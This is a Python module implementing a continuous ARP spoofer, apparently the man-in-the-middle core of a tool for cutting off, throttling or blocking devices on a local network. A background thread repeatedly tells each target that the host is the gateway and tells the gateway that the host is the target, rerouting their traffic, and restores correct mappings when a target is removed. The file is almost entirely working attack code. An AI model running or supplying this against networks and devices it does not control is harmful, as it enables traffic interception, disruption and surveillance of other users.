"""Continuous ARP spoofer — the MITM primitive behind cutoff/throttle/block.

Holds a live set of target devices. A background thread periodically poisons
each target (``gateway is at my MAC``) and the gateway (``target is at my MAC``)
so their traffic flows through this host. Removing a target — or stopping —
sends correct ARP mappings several times to heal the caches.

Thread-safe: callers add/remove targets from the asyncio side; the loop reads a
snapshot each tick under a lock. Scapy sends are blocking, hence the thread.
"""

from __future__ import annotations

import threading
import time
from dataclasses import dataclass

from app.config import settings
from app.core.logging import get_logger
from app.net import arp

log = get_logger(__name__)


@dataclass(slots=True)
class Target:
    ip: str
    mac: str


class ArpSpoofer:
    def __init__(self) -> None:
        self._targets: dict[str, Target] = {}       # ip -> Target
        self._lock = threading.Lock()
        self._thread: threading.Thread | None = None
        self._stop = threading.Event()
        self._gateway_ip = ""
        self._gateway_mac = ""
        self._our_mac = ""

    def configure(self, gateway_ip: str, gateway_mac: str, our_mac: str) -> None:
        self._gateway_ip = gateway_ip
        self._gateway_mac = gateway_mac
        self._our_mac = our_mac

    @property
    def running(self) -> bool:
        return self._thread is not None and self._thread.is_alive()

    @property
    def target_ips(self) -> set[str]:
        with self._lock:
            return set(self._targets)

    def add(self, ip: str, mac: str) -> None:
        with self._lock:
            self._targets[ip] = Target(ip=ip, mac=mac)
        self._ensure_running()

    def remove(self, ip: str) -> None:
        with self._lock:
            target = self._targets.pop(ip, None)
        if target:
            self._restore_one(target)
        if not self.target_ips:
            self.stop()

    def _ensure_running(self) -> None:
        if self.running:
            return
        if not (self._gateway_ip and self._gateway_mac and self._our_mac):
            raise RuntimeError("Spoofer not configured (gateway/our MAC unknown).")
        self._stop.clear()
        self._thread = threading.Thread(target=self._loop, name="arp-spoofer", daemon=True)
        self._thread.start()
        log.info("ARP spoofer started")

    def stop(self) -> None:
        self._stop.set()
        with self._lock:
            targets = list(self._targets.values())
            self._targets.clear()
        for t in targets:
            self._restore_one(t)
        if targets:
            log.info("ARP spoofer stopped, %d caches restored", len(targets))

    def _loop(self) -> None:
        while not self._stop.is_set():
            with self._lock:
                targets = list(self._targets.values())
            for t in targets:
                try:
                    # Tell the target we are the gateway, and vice-versa.
                    arp.spoof(t.ip, t.mac, self._gateway_ip)
                    arp.spoof(self._gateway_ip, self._gateway_mac, t.ip)
                except Exception:  # pragma: no cover
                    log.exception("Spoof send failed for %s", t.ip)
            self._stop.wait(settings.spoof_interval)

    def _restore_one(self, t: Target) -> None:
        try:
            arp.restore(t.ip, t.mac, self._gateway_ip, self._gateway_mac)
            arp.restore(self._gateway_ip, self._gateway_mac, t.ip, t.mac)
        except Exception:  # pragma: no cover
            log.exception("ARP restore failed for %s", t.ip)


spoofer = ArpSpoofer()
